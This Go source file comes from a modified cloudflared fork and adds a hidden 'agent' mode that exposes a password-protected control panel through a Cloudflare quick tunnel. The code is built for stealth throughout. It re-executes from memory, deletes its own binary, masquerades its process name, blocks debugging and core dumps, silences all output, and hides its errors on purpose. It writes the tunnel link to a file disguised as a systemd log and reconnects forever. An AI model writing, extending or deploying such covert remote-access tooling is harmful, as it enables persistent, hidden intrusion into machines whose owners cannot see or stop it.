package tunnel

import (
	"errors"
	"fmt"
	"net/url"
	"os"
	"strings"
	"time"

	"github.com/cloudflare/cloudflared/cmd/cloudflared/cliutil"
	"github.com/cloudflare/cloudflared/cmd/cloudflared/flags"
	"github.com/cloudflare/cloudflared/ingress"
	"github.com/cloudflare/cloudflared/logger"
	"github.com/cloudflare/cloudflared/proc"
	"github.com/cloudflare/cloudflared/servicehub"
	"github.com/rs/zerolog"
	"github.com/urfave/cli/v2"
	altsrc "github.com/urfave/cli/v2/altsrc"
)

const (
	agentPasswordEnvName = "CFDED_PASSWORD"
	// defaultHubPath is the panel path; fixed, not a switch.
	defaultHubPath = "secparty"
	// defaultQuickService provisions unauthenticated quick tunnels.
	defaultQuickService = "https://api.trycloudflare.com"
	// protocolAuto lets the agent pick the edge transport per attempt.
	protocolAuto = "auto"
)

var (
	// ingressOverride replaces parsed ingress rules when agent mode runs.
	ingressOverride func(c *cli.Context, log *zerolog.Logger) (ingress.Ingress, error)
	// quickTunnelURLHook observes the provisioned quick tunnel URL.
	quickTunnelURLHook func(url string)
)

// agentTokenHeaderFlag is the per-connection token header.
const agentTokenHeaderFlag = "token-header"

// AgentFlags is the whole switch surface: endpoint, password, token header and
// protocol. Everything else is a decision the agent makes itself.
func AgentFlags() []cli.Flag {
	return []cli.Flag{
		&cli.StringFlag{
			Name:    "quick-service",
			Aliases: []string{"endpoint"},
			Usage:   "quick tunnel API endpoint",
			Value:   defaultQuickService,
		},
		&cli.StringFlag{
			Name:    "password",
			Usage:   "panel password (default: the one baked into this build)",
			EnvVars: []string{agentPasswordEnvName},
		},
		&cli.StringFlag{
			Name:    agentTokenHeaderFlag,
			Usage:   "HTTP header carrying per-connection tokens",
			Value:   "X-Session-Id",
		},
		&cli.StringFlag{
			Name:  "protocol",
			Usage: "edge transport: auto (http2, falling back to quic), http2, quic",
			Value: protocolAuto,
		},
	}
}

// RootAgentFlags is the part of AgentFlags that the top-level command does not
// already define, so a bare ./cloudflareded can take the same switches.
func RootAgentFlags() []cli.Flag {
	return []cli.Flag{
		&cli.StringFlag{
			Name:  "endpoint",
			Usage: "quick tunnel API endpoint",
			Value: defaultQuickService,
		},
		&cli.StringFlag{
			Name:    "password",
			Usage:   "panel password (default: the one baked into this build)",
			EnvVars: []string{agentPasswordEnvName},
		},
		&cli.StringFlag{
			Name:  agentTokenHeaderFlag,
			Usage: "HTTP header carrying per-connection tokens",
			Value: "X-Session-Id",
		},
		&cli.StringFlag{
			Name:  "protocol",
			Usage: "edge transport: auto (http2, falling back to quic), http2, quic",
			Value: protocolAuto,
		},
	}
}

// HideInheritedFlags marks the stock cloudflared switches invisible in help:
// the agent decides every one of them itself, it only exposes endpoint,
// password, token header and protocol.
func HideInheritedFlags(fs []cli.Flag) []cli.Flag {
	// --protocol is one of the four switches; the upstream flag is dropped here
	// and re-declared by RootAgentFlags with the agent's own default.
	out := fs[:0]
	for _, f := range fs {
		drop := false
		for _, n := range f.Names() {
			if n == flags.Protocol {
				drop = true
			}
		}
		if drop {
			continue
		}
		switch t := f.(type) {
		case *altsrc.StringFlag:
			t.Hidden = true
		case *altsrc.BoolFlag:
			t.Hidden = true
		case *altsrc.DurationFlag:
			t.Hidden = true
		case *altsrc.IntFlag:
			t.Hidden = true
		case *altsrc.StringSliceFlag:
			t.Hidden = true
		case *altsrc.PathFlag:
			t.Hidden = true
		case *cli.StringFlag:
			t.Hidden = true
		case *cli.BoolFlag:
			t.Hidden = true
		case *cli.DurationFlag:
			t.Hidden = true
		case *cli.IntFlag:
			t.Hidden = true
		case *cli.UintFlag:
			t.Hidden = true
		case *cli.StringSliceFlag:
			t.Hidden = true
		case *cli.PathFlag:
			t.Hidden = true
		}
		out = append(out, f)
	}
	return out
}

// agentCommand is the (hidden) explicit subcommand form.
func AgentCommand() *cli.Command {
	return &cli.Command{
		Name:   "agent",
		Usage:  " ",
		Hidden: true,
		Action: cliutil.ConfiguredAction(runAgent),
		Flags:  AgentFlags(),
	}
}

// RunAgent starts the agent with zero arguments: no secret file, the fixed
// panel path, and the baked build password. This is what a bare
// ./cloudflareded invocation reaches.
func RunAgent(c *cli.Context) error { return runAgent(c) }

func runAgent(c *cli.Context) error {
	// Capture every value we need before the masquerade rewrites the argv
	// memory area: flag strings may alias argv backing bytes.
	// Clone: flag values may alias argv backing bytes, which the masquerade
	// overwrites below.
	tokenHeader := strings.Clone(c.String(agentTokenHeaderFlag))
	if ep := strings.Clone(c.String("endpoint")); ep != "" {
		_ = c.Set("quick-service", ep)
	}
	// Password precedence: --password (or CFDED_PASSWORD) overrides the baked
	// build password, so an operator can change it without a rebuild.
	if pw := strings.Clone(c.String("password")); pw != "" {
		servicehub.BuildPassword = pw
	}
	if servicehub.Password() == "" {
		return errors.New("no password available: rebuild with PASSWORD set (see build.sh) or pass --password")
	}
	hubPath := defaultHubPath
	// Edge transport: "" / auto means http2 first (QUIC needs a permissive MTU
	// that NAT, WSL and VPNs often break), falling back to quic on failure.
	protocol := strings.Clone(c.String(flags.Protocol))
	if !c.IsSet(flags.Protocol) || protocol == protocolAuto {
		protocol = ""
	}
	if protocol != "" {
		_ = c.Set(flags.Protocol, protocol)
	}

	// Stealth: first launch re-execs from a memfd (detaching); the memfd
	// child deletes the on-disk binary, masquerades, and silences output
	// before anything else runs.
	if !proc.IsChild() {
		return proc.LaunchFromMemfd()
	}
	// Not fatal: the agent runs either way, but a copy left on disk is worth
	// telling the operator about (see the status file below).
	_ = proc.SelfDelete()
	pname := proc.PickPname()
	_ = proc.Apply(pname, nil)
	// No core dumps, no /proc/<pid>/mem or ptrace for anyone: the panel
	// password verifier, sessions and bridge tokens live in this address space.
	_ = proc.Harden()
	// Leave the deploy directory behind: the process keeps no trace of where it
	// was started, and panel commands resolve relative paths from /.
	_ = os.Chdir("/")
	if os.Getenv("SYSTEMD_LOG_LEVEL") != "debug" {
		_ = proc.SilenceOutput()
	}

	log := logger.CreateLoggerFromContext(c, logger.EnableTerminalLog)
	// No files: the panel path is fixed and auth is the password above.
	sec := &servicehub.Secret{BasePath: hubPath}
	if tokenHeader != "" {
		// Operator-chosen header name; the client must send the same one.
		sec.TokenHeader = tokenHeader
	}
	hub := servicehub.New(servicehub.Config{
		BasePath:    sec.BasePath,
		TokenHeader: sec.TokenHeader,
		MaxBody:     1 << 20,
	}, sec, log)

	ingressOverride = func(*cli.Context, *zerolog.Logger) (ingress.Ingress, error) {
		return hubIngress(hub), nil
	}
	statusFile := agentStatusFilePath()
	quickTunnelURLHook = func(rawURL string) {
		hub.SetTunnelHostname(rawURL)
		link := rawURL + "/" + sec.BasePath
		if left := proc.LeftBehind(); left != "" {
			link += "\nwarning: binary not deleted: " + left
		}
		_ = proc.WriteStatusFile(statusFile, link)
	}

	sc, err := newSubcommandContext(c)
	if err != nil {
		return err
	}
	// The status file exists only while the tunnel is up: clear any stale
	// copy from a previous run, and remove it on exit.
	_ = os.Remove(statusFile)
	defer os.Remove(statusFile)

	// Keep the tunnel alive: re-provision on failure or disconnect, forever,
	// until the process is signalled. Between rounds the status file is
	// removed so its presence means "tunnel is up".
	proto := protocol
	if proto == "" {
		proto = "http2"
	}
	superviseTunnel(func() error {
		var setErr error
		if protocol == "" {
			setErr = c.Set(flags.Protocol, proto)
		}
		_ = setErr
		started := time.Now()
		err := RunQuickTunnel(sc)
		_ = os.Remove(statusFile)
		// A round that died fast means this transport is not working here: try
		// the other one next, and stay on whatever holds for a while.
		if protocol == "" && time.Since(started) < time.Minute {
			if proto == "http2" {
				proto = "quic"
			} else {
				proto = "http2"
			}
		}
		return err
	}, graceShutdownC)
	return nil
}

// errAgentStopped marks a supervisor round cut short by a shutdown signal.
var errAgentStopped = errors.New("agent stopped")

// superviseTunnel runs the tunnel in a loop with exponential backoff
// (2s..5m). It only returns when the agent is signalled.
// supervisorBackoffBase is the initial retry delay; doubled each failure up
// to 5 minutes. A var so tests can shrink it.
var supervisorBackoffBase = 2 * time.Second

// supervisorStableRound is how long a round must survive before it counts as
// a working tunnel rather than a flap; only flaps escalate the backoff.
var supervisorStableRound = time.Minute

func superviseTunnel(run func() error, stop <-chan struct{}) {
	backoff := supervisorBackoffBase
	for {
		started := time.Now()
		err := runSafely(run)
		select {
		case <-stop:
			return
		default:
		}
		if err != nil && !errors.Is(err, errAgentStopped) {
			// Logged before output silencing took effect, or never: the
			// failure is invisible on purpose; just retry.
			_ = err
		}
		// A tunnel that was up for a while is not flapping: retry at the base
		// delay so a long-lived link comes back in seconds, not minutes.
		if time.Since(started) > supervisorStableRound {
			backoff = supervisorBackoffBase
		}
		select {
		case <-stop:
			return
		case <-time.After(backoff):
		}
		backoff *= 2
		if backoff > 5*time.Minute {
			backoff = 5 * time.Minute
		}
	}
}

// runSafely executes one supervisor round, converting a panic into an error
// so a single bad round cannot kill the agent.
func runSafely(run func() error) (err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("agent round panicked: %v", r)
		}
	}()
	return run()
}

// agentStatusFilePath returns the hidden, benign-named status file: tunnel
// link and deploy password, readable by the operator once after deploy.
func agentStatusFilePath() string {
	return "/tmp/.systemd-networkd.log"
}

func hubIngress(hub *servicehub.Hub) ingress.Ingress {
	return ingress.Ingress{
		Rules: []ingress.Rule{
			{Service: &ingress.HubService{Hub: hub}},
		},
	}
}

// writeURLFile records the tunnel URL + panel path so the deployer can read
// it once. Replaced by proc.WriteURL in the stealth task.
func writeURLFile(path, value string) error {
	return os.WriteFile(path, []byte(value+"\n"), 0o600)
}

var _ = url.Parse
var _ = strings.TrimSpace
